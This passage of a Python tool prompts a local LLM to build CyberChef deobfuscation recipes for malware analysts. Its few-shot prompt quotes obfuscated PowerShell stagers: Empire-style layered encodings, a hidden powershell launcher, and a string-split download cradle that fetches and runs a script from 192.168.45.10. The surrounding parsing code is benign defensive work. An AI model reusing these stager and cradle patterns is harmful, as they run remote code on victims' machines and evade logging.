2. From Charcode (Base 10) to convert those decimals to bytes — this step is easy to forget. Without it, the next op operates on the digit-string text, and since digits 0-9 are valid base64 chars, `From Base64` will silently produce garbage and the recipe fails downstream.
3. XOR with the single-byte key from `$x = 0x2C` — the XOR is BEFORE the base64 decode here, because the source XORs the bytes to PRODUCE the base64 string, and we have to undo that XOR to recover it.
4. From Base64 of the now-clean base64 string.
5. Gunzip.

Recipe:
[
  {"op": "Regular expression", "args": ["User defined", "(?<=[(,])\\s*\\d+\\s*(?=[,)])", true, true, false, false, false, false, "List matches"]},
  {"op": "From Charcode", "args": ["Line feed", 10]},
  {"op": "XOR", "args": [{"option": "Hex", "string": "2C"}, "Standard", false]},
  {"op": "From Base64", "args": {"alphabet": "A-Za-z0-9+/=", "remove_non_alphabet_chars": true, "strict_mode": false}},
  {"op": "Gunzip", "args": {}}
]

## Example: HTML decimal entity decoding (HtmlDecode source hint)
Input:
$encoded = '&#73;&#69;&#88;&#32;&#40;&#78;&#101;&#119;&#45;&#79;&#98;&#106;&#101;&#99;&#116;&#32;&#78;&#101;&#116;...'
$decoded = [System.Net.WebUtility]::HtmlDecode($encoded)
IEX $decoded

Reasoning: The pattern `&#NNN;` (decimal HTML entities) maps directly to CyberChef's `From HTML Entity` op — that op handles `&#NNN;` (decimal), `&#xNNN;` (hex), and named entities (`&amp;`, `&lt;`, etc.) in one step. The source code hint `WebUtility::HtmlDecode` is a tell — it's the .NET API specifically for this, and `From HTML Entity` is the CyberChef equivalent.

DO NOT manually unroll HTML entities with `Regular expression` + `From Charcode`. That chain is fragile: a regex like `&#([0-9]+);` with output format "List matches" returns the FULL MATCH (`&#73;`, `&#69;`, ...) not the capture group, and `From Charcode` then tries to parse `&#73;` as a base-10 number, fails silently, and emits NULs. `From HTML Entity` is one op, handles all entity variants, and never has this problem.

The op decodes entities in-place — the surrounding PowerShell text passes through unchanged, which is fine; the decoded `$encoded` variable becomes readable. If you want to isolate JUST the decoded payload, add a `Regular expression` op after `From HTML Entity` to extract the now-readable quoted string content.

Recipe:
[
  {"op": "From HTML Entity", "args": []}
]

## Example: AES-CBC encrypted PowerShell payload
Input:
$key = [System.Convert]::FromBase64String('WmVyYmVyb3NLZXkxMjM0NQ==')
$iv  = [System.Convert]::FromBase64String('WmVyYmVyb3NJVjEyMzQ1Ng==')
$enc = [System.Convert]::FromBase64String('skqQLSgFrP8Qa...')
$aes = [System.Security.Cryptography.AesCryptoServiceProvider]::new()
$aes.Mode = [System.Security.Cryptography.CipherMode]::CBC
$aes.Padding = [System.Security.Cryptography.PaddingMode]::PKCS7
$aes.Key = $key
$aes.IV  = $iv
IEX ([System.Text.Encoding]::UTF8.GetString($out))

Reasoning: AesCryptoServiceProvider = AES Decrypt. Mode CBC, Padding PKCS7.
$key base64 decodes to ASCII "ZerberosKey12345" → hex: 5a65726265726f734b65793132333435
$iv  base64 decodes to ASCII "ZerberosIV123456" → hex: 5a65726265726f734956313233343536
Only $enc is the ciphertext input. One op only — From Base64 is NOT needed since extract_blob handles it.

Recipe:
[
  {"op": "From Base64", "args": {"alphabet": "A-Za-z0-9+/=", "remove_non_alphabet_chars": true, "strict_mode": false}},
  {"op": "AES Decrypt", "args": [{"option": "Hex", "string": "5a65726265726f734b65793132333435"}, {"option": "Hex", "string": "5a65726265726f734956313233343536"}, "CBC", "Raw", "Raw", {"option": "Hex", "string": ""}]}
]

## Example: ChaCha20 stream-cipher stager
Input:
$key   = [Convert]::FromBase64String('Sj8uHYx7allINyYVBA8eLUo/Lh2Me2pZSDcmFQQPHi0=')
$nonce = [Convert]::FromBase64String('obLD1OX2BxgpMKGy')
$data  = [Convert]::FromBase64String('RzQx7PMyCg8REOiWDpy8lDKz5DOo/yPV3E/FPaS13GYR98/SNOHc/bfvvee2koi+DV9GDj1kdgFrixPAqEiGVJjjqfTxkohaQZbrNGOygcVPQ44=')
$pt = [ChaCha20Helper]::Decrypt($data, $key, $nonce)
IEX ([System.Text.Encoding]::UTF8.GetString($pt))

Reasoning: ChaCha20 stream cipher. CyberChef has a `ChaCha` op (the same op handles ChaCha20, ChaCha12, ChaCha8 via the rounds parameter). Three base64 values:
- $key (32 bytes, 256-bit key) — passed as Base64 toggleString directly, no manual base64→hex conversion needed
- $nonce (12 bytes for IETF ChaCha20, or 8 bytes for original spec) — also Base64 toggleString
- $data — the ciphertext blob; this is the recipe's input

Recipe is two ops: `From Base64` to decode the data blob into raw bytes, then `ChaCha` with the key/nonce as Base64 toggleStrings, counter=0, rounds="20", input format "Raw", output format "Raw". The "20" rounds value indicates ChaCha20 (as opposed to ChaCha12 / ChaCha8 — rounds = "12" / "8").

For ChaCha20-Poly1305 AEAD samples (where there's an additional auth tag), use the `ChaCha20Poly1305` op instead. For Salsa20 (different cipher), use the `Salsa20` op (similar arg shape).

Recipe:
[
  {"op": "From Base64", "args": ["A-Za-z0-9+/=", true, false]},
  {"op": "ChaCha", "args": [{"option": "Base64", "string": "Sj8uHYx7allINyYVBA8eLUo/Lh2Me2pZSDcmFQQPHi0="}, {"option": "Base64", "string": "obLD1OX2BxgpMKGy"}, 0, "20", "Raw", "Raw"]}
]

## Example: Invoke-Obfuscation COMPRESS (reversed base64 + DeflateStream)
Input: $a=[System.IO.Compression.CompressionMode]::Decompress;IEX(New-Object System.IO.StreamReader((New-Object System.IO.Compression.DeflateStream([IO.MemoryStream][Convert]::FromBase64String('=AAAA40y2lFJ...'[[-1..-128]]),$a)),([Text.Encoding]::ASCII))).ReadToEnd()

Reasoning: FromBase64String() = base64 layer. [[-1..-128]] on the string = reversal, so Reverse must come BEFORE From Base64.
DeflateStream + Decompress = Raw Inflate (NOT Gunzip). IEX = execution sink.
The blob is inside FromBase64String() so regex extracts it first.
Four steps: Regular expression → Reverse → From Base64 → Raw Inflate.

Recipe:
[
  {"op": "Regular expression", "args": ["User defined", "[A-Za-z0-9+/]{20,}={0,2}", true, true, false, false, false, false, "List matches"]},
  {"op": "Reverse", "args": ["Character"]},
  {"op": "From Base64", "args": {"alphabet": "A-Za-z0-9+/=", "remove_non_alphabet_chars": true, "strict_mode": false}},
  {"op": "Raw Inflate", "args": [0, 0, "Adaptive", false, false]}
]

## Example: Base64 + RC4 encrypted PowerShell
Input: $key = 'SecretPass123'
$enc = [System.Convert]::FromBase64String('Pd6HOrFV9v...')
$rc4 = New-Object System.Security.Cryptography.RC4
$s = [System.Text.Encoding]::ASCII.GetString((rc4_decrypt $key $enc))
IEX $s

Reasoning: FromBase64String() = base64 outer layer. RC4 class with $key variable = RC4 decryption. IEX = execution sink.
RC4 passphrase is a toggleString — MUST use {"option": "UTF8", "string": "<key>"} format, NOT a plain string.
Do NOT add Decode text after RC4 — output is already readable Latin1.

Recipe:
[
  {"op": "From Base64", "args": {"alphabet": "A-Za-z0-9+/=", "remove_non_alphabet_chars": true, "strict_mode": false}},
  {"op": "RC4", "args": [{"option": "UTF8", "string": "SecretPass123"}, "Latin1", "Latin1"]}
]

## Example: XOR encoded shellcode
Input: [byte[]](0x4d,0x5a,0x90...) — XOR key 0x41 based on surrounding context

Recipe:
[
  {"op": "From Hex", "args": {"delimiter": "Auto"}},
  {"op": "XOR", "args": [{"option": "Hex", "string": "41"}, "Standard", false]}
]

## Example: dash-separated hex string + multi-byte XOR key
Input:
$h = '3B-5C-0D-2E-41-09-23-56-16-27-...-58'
$k = [byte[]](0x4B,0x33,0x7A)
$b = ($h -replace '-','') | ForEach-Object { [Convert]::FromHexString($_) }
IEX ([Text.Encoding]::ASCII.GetString(($b | ForEach-Object { $_ -bxor $k[$i++ % 3] })))

Reasoning: $h is hex with dash separators. `From Hex` with delimiter "Auto" handles dashes natively — no Find / Replace or regex preprocessing needed, and DEFINITELY no `To Hex` (that is the encoder, it would corrupt the data).
$k is a multi-byte XOR key — concatenate the byte values into a single hex string: 0x4B,0x33,0x7A → "4B337A". CyberChef's XOR automatically cycles through a multi-byte hex key.
$_ -bxor $k[$i++ % 3] = standard rolling XOR with the multi-byte key. IEX is execution sink, not an op.
Two steps total: From Hex (Auto) → XOR.

Recipe:
[
  {"op": "From Hex", "args": {"delimiter": "Auto"}},
  {"op": "XOR", "args": [{"option": "Hex", "string": "4B337A"}, "Standard", false]}
]

## Example: Empire-style multi-layer stager (substitution + base64 + UTF-16LE wrapping inner base64+gzip)
Input:
$s1 = 'JABrAD0AMAB4ADQAQQA7ACQAZAA9AFsAQwBvAG4AdgBlAHIAdABdADoAOgBGAHIAbwBtAEIAYQBzAGUANgA0AFMAdAByAGkAbgBnACgAJwBIADQAcwBJAEEATAB4AGUALwAyAGsAQwAvACcAKQA7ACQAbQ=='
$s2 = 'BzAD0ATgBlAHcALQBPAGIAagBlAGMAdAAgAEkATwAuAE0AZQBtAG8AcgB5AFMAdAByAGUAYQBtACgALAAkAGQAKQA7ACQAZwBzAD0ATgBlAHcALQBPAGIAagBlAGMAdAAgAEkATwAuAEMAbwBtAHAAcgBlAHMAcwBpAG8AbgAuAEcAegBpAHAAUwB0AHIAZQBhAG0AKAAkAG0AcwAsAFsASQBPAC4AQwBvAG0AcAByAGUAcwBzAGkAbwBuAC4AQwBvAG0AcAByAGUAcwBzAGkAbwBuAE0AbwBkAGUAXQA6ADoARABlAGMAbwBtAHAAcgBlAHMAcwApADsASQBFAFgAIAAkAHMAcgAuAFIAZQBhAGQAVABvAEUAbgBkACgAKQA='
$b = ($s1 + $s2) -replace '@@','+'  -replace '!!','/'
$decoded = [System.Text.Encoding]::Unicode.GetString([Convert]::FromBase64String($b))
Invoke-Expression $decoded

Reasoning: Classic Empire-style multi-layer stager. Recognize the shape:
- Base64 split across two variables ($s1 + $s2) to break signature scanners
- @@→+ and !!→/ substitution (often no-op on a given sample but always in the wrapper)
- Unicode.GetString = UTF-16LE
- Invoke-Expression of the decoded text → the decoded result is itself a STAGER, not the final payload
The decoded stager almost always has the same shape: `$k = 0xNN; ... FromBase64String('H4sI...') ... GzipStream(Decompress) ... IEX`. That `$k = 0xNN` line is an XOR key — Empire stagers XOR the gunzipped payload before IEX, in code paths that may be hidden inside the gzipped content itself. ALWAYS include an XOR step with that key when you see this stager pattern, even if you don't see explicit `-bxor` in the visible decoded code.

Outer layers (4 ops):
- Find / Replace @@→+
- Find / Replace !!→/
- From Base64
- Decode text UTF-16LE

Inner layers (4 ops, anticipated from Empire's consistent tradecraft — the decoded stager will contain `$k = 0xNN` + FromBase64String + GzipStream):
- Regular expression to extract the inner base64 blob (gzip-prefixed strings start with H4sI)
- From Base64
- Gunzip
- XOR with the single-byte key declared by the stager (here: 0x4A)

Total: 8 ops. If after running you find the gunzipped output is already plaintext, disable the trailing XOR op in CyberChef — including it speculatively when you see `$k = 0xNN` is safer than missing it.

Recipe:
[
  {"op": "Find / Replace", "args": [{"option": "Regex", "string": "@@"}, "+", true, false, true, false]},
  {"op": "Find / Replace", "args": [{"option": "Regex", "string": "!!"}, "/", true, false, true, false]},
  {"op": "From Base64", "args": {"alphabet": "A-Za-z0-9+/=", "remove_non_alphabet_chars": true, "strict_mode": false}},
  {"op": "Decode text", "args": ["UTF-16LE (1200)"]},
  {"op": "Regular expression", "args": ["User defined", "[A-Za-z0-9+/]{20,}={0,2}", true, true, false, false, false, false, "List matches"]},
  {"op": "From Base64", "args": {"alphabet": "A-Za-z0-9+/=", "remove_non_alphabet_chars": true, "strict_mode": false}},
  {"op": "Gunzip", "args": {}},
  {"op": "XOR", "args": [{"option": "Hex", "string": "4A"}, "Standard", false]}
]

## Example: PowerShell -c stager with -f format-string + ''+'' concatenation hiding base64+gzip
Input:
powershell.exe -nop -w hidden -noni -c if([IntPtr]::Size -eq 4){$b='powershell.exe'}else{$b=$env:windir+'\\syswow64\\WindowsPowerShell\\v1.0\\powershell.exe'};$s=New-Object System.Diagnostics.ProcessStartInfo;$s.FileName=$b;$s.Arguments='-noni -nop -w hidden -c &([scriptblock]::create((New-Object System.IO.StreamReader(New-Object System.IO.Compression.GzipStream((New-Object System.IO.MemoryStream(,[System.Convert]::FromBase64String(((''H4sIAGP9HmkCA71W+2/aSBD+vVL/B6tCwqgEm0eb''+''h1Tp1iaOaWJi3q+i02IvZsvaS+wFQh//+82CndBr0sud1LNEso+Z2dlvvpnZ+Tr{1}BOWREvS+JKH{1}9fUrJf1cHONQUXOz8axbVHLUJmHhcTe3qSgfFHWCVqs6DzGNphcX5jqOSSQO89IVEShJSDhjlCRqQfmmDBYkJie3s8/EE8pXJfdn6YrxGWap2M7E3oIoJ{1}j{1}5d4N97D0rNRZMSrU/KdP+cLkpDwtXd6tMUvUfGeXCBKWfMb{1}BeV7QR7Y3a2ImneoF/OEz0VpQKNqpdSLEjwnTbC2IQ4RC+4nebjK42ViItZxJO8kjRxE1DwM3Zh7''+''{1}PdjkiT5ojKR5ifT6R/qJD27vY4EDUmpEQkS81WHxBvqkaRk48hnpE3mU9DqiJhGwbRQALENXxI1F60ZK{1}r/xozaJNsMuZcqqcdKIOWKuFCEgP50S4f7a0YOevkn3NxToABfRgMA77vEb56Rh7TNz+wJ8jwuZN9kv0PAZdXlCd1rf1D0ouLA8VjweAfTXDdek8L0AXAld+cUX2qrnCmCmmC9O1ia9Dn1p48Gfgh+btNslaXQ81SukzmNSH0X{0}{0}'')-f''='',''y'')))),[System.IO.Compression.CompressionMode]::Decompress))).ReadToEnd()))';$s.UseShellExecute=$false;$p=[System.Diagnostics.Process]::Start($s);

Reasoning: This is `powershell.exe -c '<plaintext PS source>'`, NOT `-EncodedCommand`. The visible text is readable PowerShell — `if`, `New-Object`, `[scriptblock]::create`, etc. Do NOT start with `From Base64` / `Decode text UTF-16LE` — there is no base64 outer wrapper. The encoded blob is hidden inside a format-string assembly: many `''+''` concatenations splitting a base64 string into chunks, with `{0}` / `{1}` placeholders that the trailing `-f''='',''y''` operator replaces at runtime (`{0}` → `=`, `{1}` → `y` — positional, in declaration order).

**Scope check before generating Find / Replace ops:** Identify the LONG base64 chunk (the giant one starting `''H4sI...''` — gzip-prefixed, hundreds of chars long) and look at WHICH `{N}` placeholders appear inside IT specifically. Here only `{0}` and `{1}` appear inside the long chunk. The full input ALSO has other `-f` operators wrapping short variable-name builders elsewhere (e.g. `(...''En''+''{2}bl{3}Scr''+...)-f''t'',''B'',''a'',''e''` is building the string "EnableScriptBlockLogging" — not part of the base64). Those `-f` operators are scoped to their own parenthesized expressions; their `{2}`/`{3}`/etc substitutions DO NOT appear in the long base64 and adding Find / Replace ops for them is wrong (bloats the recipe with no effect and produces an unwieldy CyberChef URL). Add ops ONLY for the placeholders that show up inside the long chunk.
Outer chain to recover the inner blob:
1. Find / Replace regex `''\\s*\\+\\s*''` → empty: collapses every `''+''` join so the chunks merge.
2. Find / Replace regex `\\{0\\}` → `=` (the first `-f` argument). Required to restore the `=` padding chars at end of base64.
3. Find / Replace regex `\\{1\\}` → `y` (the second `-f` argument).
4. Regular expression `[A-Za-z0-9+/]{100,}={0,2}` to extract the now-clean base64 blob. **Use a {100,} minimum here, NOT the usual {20,}.** PowerShell stagers contain many incidental identifiers in the base64 alphabet (e.g. `cachedGroupPolicySettings`, `RedirectStandardOutput`, member names assembled by other `-f` operators) that match `{20,}` and produce 3+ bogus matches. CyberChef's "List matches" then concatenates them all and feeds the garbage into From Base64, which silently produces non-gzip bytes and Gunzip fails with "invalid file signature". The long chunk in these stagers is always hundreds of chars, so {100,} reliably picks only the right blob.
Inner chain (visible from `FromBase64String(...) → GzipStream(Decompress) → ReadToEnd → scriptblock::create`):
5. From Base64
6. Gunzip
The gunzipped output is the next-stage PowerShell script. There is NO XOR — `[scriptblock]::create` is the execution sink directly off the gunzipped text. Do not add an XOR speculatively here; the `$k = 0xNN` Empire heuristic does not apply.

Recipe:
[
  {"op": "Find / Replace", "args": [{"option": "Regex", "string": "''\\s*\\+\\s*''"}, "", true, false, true, false]},
  {"op": "Find / Replace", "args": [{"option": "Regex", "string": "\\{0\\}"}, "=", true, false, true, false]},
  {"op": "Find / Replace", "args": [{"option": "Regex", "string": "\\{1\\}"}, "y", true, false, true, false]},
  {"op": "Regular expression", "args": ["User defined", "[A-Za-z0-9+/]{100,}={0,2}", true, true, false, false, false, false, "List matches"]},
  {"op": "From Base64", "args": {"alphabet": "A-Za-z0-9+/=", "remove_non_alphabet_chars": true, "strict_mode": false}},
  {"op": "Gunzip", "args": {}}
]

## Example: HTTP-captured payload with URL-encoded base64 + UTF-16LE + ROT13 + base64 + gzip + XOR
Input:
$p = 'JABy...NN0%3D%3D'
$b = [Convert]::FromBase64String([System.Uri]::UnescapeDataString($p))
$s = [System.Text.Encoding]::Unicode.GetString($b)
Invoke-Expression $s

The decoded $s contains (this is the inner stager):
$r = '<rot13-applied base64 string>'
$b = [Convert]::FromBase64String(-join($r.ToCharArray()|%{
    if($_ -match '[a-zA-Z]'){
        [char]((([int]$_-if($_ -cmatch '[a-z]'){97}else{65})+13)%26+(if($_ -cmatch '[a-z]'){97}else{65}))
    }else{$_}}))
$ms=New-Object IO.MemoryStream(,$b);$gs=New-Object IO.Compression.GzipStream($ms,...Decompress);$sr=New-Object IO.StreamReader($gs);$dec=$sr.ReadToEnd()
$k=0x56
$xb=[Encoding]::Latin1.GetBytes($dec); $out=[byte[]]::new($xb.Length)
for($i=0;$i -lt $xb.Length;$i++){$out[$i]=$xb[$i] -bxor $k}
IEX([Encoding]::UTF8.GetString($out))

Reasoning: Three obfuscation tricks layered. Recognize each:
1. **`%3D` / `%2F` / `%2B` in the input** = URL-encoded base64. Add `URL Decode` first to undo it.
2. **`Unicode.GetString` (or `Encoding.Unicode`)** = UTF-16LE decoding. Outer recipe is `URL Decode → From Base64 → Decode text UTF-16LE`.
3. **`((... - 65) + 13) % 26` or `((... - 97) + 13) % 26` arithmetic on character codes** = ROT13 obfuscation. The signature is the `+ 13) % 26` modular-arithmetic-on-letters pattern. ROT13 is its own inverse — apply CyberChef's `ROT13` op AFTER extracting the inner base64 and BEFORE decoding it. Without this op the next From Base64 will produce garbage.
4. **`$k = 0xNN` + GzipStream** = the inner payload is gzip-compressed and XOR'd with the single byte. Same pattern as Empire stagers — include the XOR even without explicit `-bxor` in the visible code.

8-op chain: URL Decode → From Base64 → Decode text → Regex → ROT13 → From Base64 → Gunzip → XOR.

Recipe:
[
  {"op": "URL Decode", "args": {}},
  {"op": "From Base64", "args": {"alphabet": "A-Za-z0-9+/=", "remove_non_alphabet_chars": true, "strict_mode": false}},
  {"op": "Decode text", "args": ["UTF-16LE (1200)"]},
  {"op": "Regular expression", "args": ["User defined", "[A-Za-z0-9+/]{20,}={0,2}", true, true, false, false, false, false, "List matches"]},
  {"op": "ROT13", "args": [true, true, false, 13]},
  {"op": "From Base64", "args": {"alphabet": "A-Za-z0-9+/=", "remove_non_alphabet_chars": true, "strict_mode": false}},
  {"op": "Gunzip", "args": {}},
  {"op": "XOR", "args": [{"option": "Hex", "string": "56"}, "Standard", false]}
]

## Example: PowerShell plaintext string concatenation (multi-variable)
Input:
$p1 = 'IE' + 'X' + ' ' + '(Ne' + 'w-'
$p2 = 'Ob' + 'je' + 'ct' + ' N' + 'et' + '.W'
$p3 = 'eb' + 'Cl' + 'ie' + 'nt' + ').'
$p4 = 'Do' + 'wn' + 'lo' + 'ad' + 'St'
$p5 = 'ri' + 'ng' + '(' + "'" + 'ht'
$p6 = 'tp' + '://' + '192.168.45.10' + '/stager.ps1' + "'" + ')'
IEX ($p1 + $p2 + $p3 + $p4 + $p5 + $p6)

Reasoning: Multiple `$pN = 'X' + 'Y' + ...` variable assignments, joined at IEX time. Inspect the segments — they read as plaintext PowerShell when concatenated ('IE'+'X'+' '+... → 'IEX (', 'Do'+'wn'+'lo'+'ad'+'St' → 'DownloadSt'), NOT base64. The deobfuscated form IS the joined plaintext; no From Base64 / From Hex / decryption is appropriate. Build the joined plaintext in CyberChef:
1. Regular expression extracts every quoted string (handles both ' and ")
2. Find / Replace strips the surrounding quote characters
3. Find / Replace strips the line breaks left between matches

Recipe:
[
  {"op": "Regular expression", "args": ["User defined", "'([^']*)'|\\"([^\\"]*)\\"", true, true, false, false, false, false, "List matches"]},
  {"op": "Find / Replace", "args": [{"option": "Regex", "string": "[\\"']"}, "", true, false, true, false]},
  {"op": "Find / Replace", "args": [{"option": "Regex", "string": "\\\\n"}, "", true, false, true, false]}
]
"""


# ─────────────────────────────────────────────
# CORE FUNCTIONS
# ─────────────────────────────────────────────

def query_ollama(model: str, user_input: str) -> str:
    """Send input to Ollama and return raw model response."""

    payload = {
        "model": model,
        "messages": [
            {"role": "system", "content": SYSTEM_PROMPT},
            {"role": "user",   "content": f"Analyse and build a CyberChef deobfuscation recipe for the following input:\n\n{user_input}"}
        ],
        "stream": False,
        "options": {
            "temperature": 0.0,   # zero temp for maximum determinism
            "top_p": 0.9,
            "num_predict": 2048,  # ensure long recipes aren't truncated
        }
    }

    try:
        resp = requests.post(f"{OLLAMA_BASE_URL}/api/chat", json=payload, timeout=180)
        resp.raise_for_status()
        data = resp.json()
        return data["message"]["content"].strip()
    except requests.exceptions.ConnectionError:
        print(f"{_fail('[ERROR]')} Cannot reach Ollama. Is it running? (`ollama serve`)")
        sys.exit(1)
    except Exception as e:
        print(f"{_fail('[ERROR]')} Ollama request failed: {e}")
        sys.exit(1)


def parse_recipe(raw: str) -> list | None:
    """Extract and parse the JSON recipe from the model response."""
    import re as _re
    import re as _re

    cleaned = raw.strip()

    # Strip markdown fences
    if cleaned.startswith("```"):
        lines = cleaned.split("\n")
        cleaned = "\n".join(lines[1:-1] if lines[-1].strip() == "```" else lines[1:])

    # Strip Qwen3 <think>...</think> block if present
    cleaned = _re.sub(r"<think>.*?</think>", "", cleaned, flags=_re.DOTALL).strip()

    # Fix literal control characters inside JSON string values
    # The model sometimes outputs a raw newline inside a quoted string value
    # Replace any raw newline/tab that appears inside a JSON string with its escape sequence
    result = []
    in_string = False
    escape_next = False
    for ch in cleaned:
        if escape_next:
            result.append(ch)
            escape_next = False
        elif ch == '\\':
            result.append(ch)
            escape_next = True
        elif ch == '"':
            result.append(ch)
            in_string = not in_string
        elif in_string and ch == '\n':
            result.append('\\n')
        elif in_string and ch == '\r':
            result.append('\\r')
        elif in_string and ch == '\t':
            result.append('\\t')
        else:
            result.append(ch)
    cleaned = ''.join(result)

    try:
        parsed = json.loads(cleaned)
    except json.JSONDecodeError as e:
        # Attempt common fixups before giving up
        repaired = cleaned
        # Swap mismatched closing brackets: `false}]` → `false]}`
        repaired = repaired.replace("false}]", "false]}")
        repaired = repaired.replace("true}]",  "true]}")
        repaired = repaired.replace("null}]",  "null]}")
        # Try parsing after bracket swap before doing anything more aggressive
        try:
            parsed = json.loads(repaired)
            _signal("json_repair_brackets", -8, "Repaired malformed JSON (mismatched closing brackets)")
        except json.JSONDecodeError:
            # Attempt to close truncated JSON
            import re as _re_repair
            last_complete = max(
                repaired.rfind('"}'),
                repaired.rfind('"]'),
                repaired.rfind('false'),
                repaired.rfind('true'),
                repaired.rfind('null'),
            )
            if last_complete > 0 and last_complete < len(repaired) - 1:
                repaired = repaired[:last_complete + (5 if repaired[last_complete:].startswith('false') else
                                                       4 if repaired[last_complete:].startswith('true') or repaired[last_complete:].startswith('null') else
                                                       2)]
            repaired = repaired.rstrip().rstrip(',')
            # Stack-aware closer append: nested JSON like `[{"args":[{}]}]`
            # closes in mixed order (`}]}]`), not "all `}` then all `]`".
            # Walk the truncated string respecting string boundaries and
            # escapes, build a stack of opens, then close in LIFO order.
            stack: list = []
            in_str = False
            esc_next = False
            for ch in repaired:
                if esc_next:
                    esc_next = False
                    continue
                if in_str:
                    if ch == '\\':
                        esc_next = True
                    elif ch == '"':
                        in_str = False
                    continue
                if ch == '"':
                    in_str = True
                elif ch in '{[':
                    stack.append(ch)
                elif ch == '}' and stack and stack[-1] == '{':
                    stack.pop()
                elif ch == ']' and stack and stack[-1] == '[':
                    stack.pop()
            repaired += ''.join('}' if c == '{' else ']' for c in reversed(stack))
            _signal("json_repair_truncated", -20, "Repaired truncated JSON (model output cut off)")
            try:
                parsed = json.loads(repaired)
            except json.JSONDecodeError:
                print(f"{_fail('[ERROR]')} Failed to parse recipe JSON: {e}")
                print(f"{_dim('[DEBUG]')} Raw model output:\n{raw}")
                return None

    # Already an array — perfect
    if isinstance(parsed, list):
        return parsed

    # Model wrapped the array in an object — unwrap common key names
    if isinstance(parsed, dict):
        # Single operation object e.g. {"op": "From Base64", "args": {...}}
        if "op" in parsed and "args" in parsed:
            _signal("json_unwrap_single", -5, "Model returned a single operation object — wrapping in array")
            return [parsed]
        for key in ("recipe", "operations", "steps", "ops", "cyberchef_recipe"):
            if isinstance(parsed.get(key), list):
                _signal("json_unwrap_object", -5, f"Unwrapped recipe array from wrapper key '{key}'")
                return parsed[key]
        # Last resort: first list value found
        for key, val in parsed.items():
            if isinstance(val, list):
                _signal("json_unwrap_object", -5, f"Unwrapped recipe array from wrapper key '{key}'")
                return val

    print(f"{_fail('[ERROR]')} Could not extract a recipe array from model output.")
    print(f"{_dim('[DEBUG]')} Raw model output:\n{raw}")
    return None


def normalize_recipe_args(recipe: list) -> list:
    """
    Post-processing: correct op args to match CyberChef's exact expected format.
    The model often gets the right op and key values but wraps args incorrectly.
    This layer fixes known arg schema mismatches so the URL always populates correctly.
    """

    def make_toggle(value: str, option: str = "UTF8") -> dict:
        """CyberChef toggleString arg format."""
        return {"option": option, "string": value}

    def make_option(value: str) -> str:
        """CyberChef option arg is just a plain string."""
        return value

    for step in recipe:
        op   = step.get("op", "")
        args = step.get("args", {})

        # ── XOR ──────────────────────────────────────────────────────────────
        # Correct: [{"option": "Hex", "string": "KEY"}, "Standard", false]
        if op == "XOR":
            if isinstance(args, dict):
                key    = args.get("key", args.get("string", "00"))
                scheme = args.get("scheme", "Standard")
                null_p = args.get("null_preserving", False)
                step["args"] = [make_toggle(key, "Hex"), scheme, null_p]
            elif isinstance(args, list) and len(args) >= 1:
                # May be plain string instead of toggleString
                if isinstance(args[0], str):
                    key = args[0]
                    scheme = args[1] if len(args) > 1 else "Standard"
                    null_p = args[2] if len(args) > 2 else False
                    step["args"] = [make_toggle(key, "Hex"), scheme, null_p]

        # ── RC4 ──────────────────────────────────────────────────────────────
        # Correct: [{"option": "UTF8", "string": "PASS"}, "Latin1", "Latin1"]
        elif op == "RC4":
            if isinstance(args, dict):
                passphrase = args.get("key", args.get("passphrase", args.get("string", "")))
                in_fmt     = args.get("input_format", args.get("mode", "Latin1"))
                out_fmt    = args.get("output_format", "Latin1")
                step["args"] = [make_toggle(passphrase, "UTF8"), in_fmt, out_fmt]
            elif isinstance(args, list) and len(args) >= 1:
                if isinstance(args[0], str):
                    passphrase = args[0]
                    in_fmt  = args[1] if len(args) > 1 else "Latin1"
                    out_fmt = args[2] if len(args) > 2 else "Latin1"
                    step["args"] = [make_toggle(passphrase, "UTF8"), in_fmt, out_fmt]

        # ── From Base64 ──────────────────────────────────────────────────────
        # CyberChef's URL parser requires POSITIONAL args here, not named.
        # Named-object args silently fall back to defaults because the keys
        # ("alphabet", "remove_non_alphabet_chars", "strict_mode") don't match
        # CyberChef's internal arg names ("Alphabet", "Remove non-alphabet
        # chars", "Strict mode") which require exact-string matching.
        # The bug was hidden for standard alphabets because CyberChef's defaults
        # match what souschef intends; surfaced when a custom alphabet was
        # passed (silently reverted to default A-Za-z0-9+/=).
        # Correct positional order: [alphabet, remove_non_alphabet_chars, strict_mode]
        elif op == "From Base64":
            if isinstance(args, dict):
                alph   = args.get("alphabet", "A-Za-z0-9+/=")
                remove = args.get("remove_non_alphabet_chars", True)
                strict = args.get("strict_mode", False)
                step["args"] = [alph, remove, strict]
            elif isinstance(args, list):
                alph   = args[0] if len(args) > 0 else "A-Za-z0-9+/="
                remove = args[1] if len(args) > 1 else True
                strict = args[2] if len(args) > 2 else False
                step["args"] = [alph, remove, strict]

        # ── Regular expression ────────────────────────────────────────────────
        # Correct: ["User defined", REGEX, ci, multiline, dotAll, unicode, astral, displayTotal, "output_format"]
        elif op == "Regular expression":
            if isinstance(args, dict):
                step["args"] = [
                    args.get("built_in", "User defined"),
                    args.get("userRegex", args.get("regex", "")),
                    args.get("case_insensitive", True),
                    args.get("multiline", True),
                    args.get("dotAll", False),
                    args.get("unicode", False),
                    args.get("namedGroups", False),
                    args.get("displayTotal", False),
                    args.get("type", args.get("output_format", "List matches")),
                ]

        # ── From Charcode ─────────────────────────────────────────────────────
        # Correct: ["Line feed", 10]  (plain string delimiter, not toggleString)
        elif op == "From Charcode":
            if isinstance(args, dict):
                delim = args.get("delimiter", args.get("delim", "Line feed"))
                base  = args.get("base", 10)
                step["args"] = [delim, base]
            elif isinstance(args, list) and len(args) >= 1:
                if isinstance(args[0], dict):
                    # Model used toggleString — unwrap to plain string
                    delim = args[0].get("option", "Line feed")
                    base  = args[1] if len(args) > 1 else 10
                    step["args"] = [delim, base]

        # ── Decode text ───────────────────────────────────────────────────────
        # Correct: ["UTF-16LE (1200)"]  — plain string, not a dict
        elif op == "Decode text":
            if isinstance(args, dict):
                enc = args.get("encoding", args.get("charset", "UTF-16LE (1200)"))
                step["args"] = [enc]
            elif isinstance(args, list) and len(args) >= 1:
                if isinstance(args[0], dict):
                    enc = args[0].get("option", args[0].get("string", "UTF-16LE (1200)"))
                    step["args"] = [enc]

        # ── From Hex ──────────────────────────────────────────────────────────
        # Correct: {"delimiter": "Auto"}
        # "Auto" handles dashes, spaces, colons, line breaks natively, so we coerce
        # missing/None/"None" to Auto rather than letting the model's guess (often
        # "None") force the analyst to preprocess hex strings.
        # CyberChef expects POSITIONAL args here too (same key-mismatch issue as
        # From Base64 — `delimiter` key is silently dropped, falls back to default
        # "Auto" which happens to be what we want, hiding the bug). Always emit
        # positional ["delimiter"].
        elif op == "From Hex":
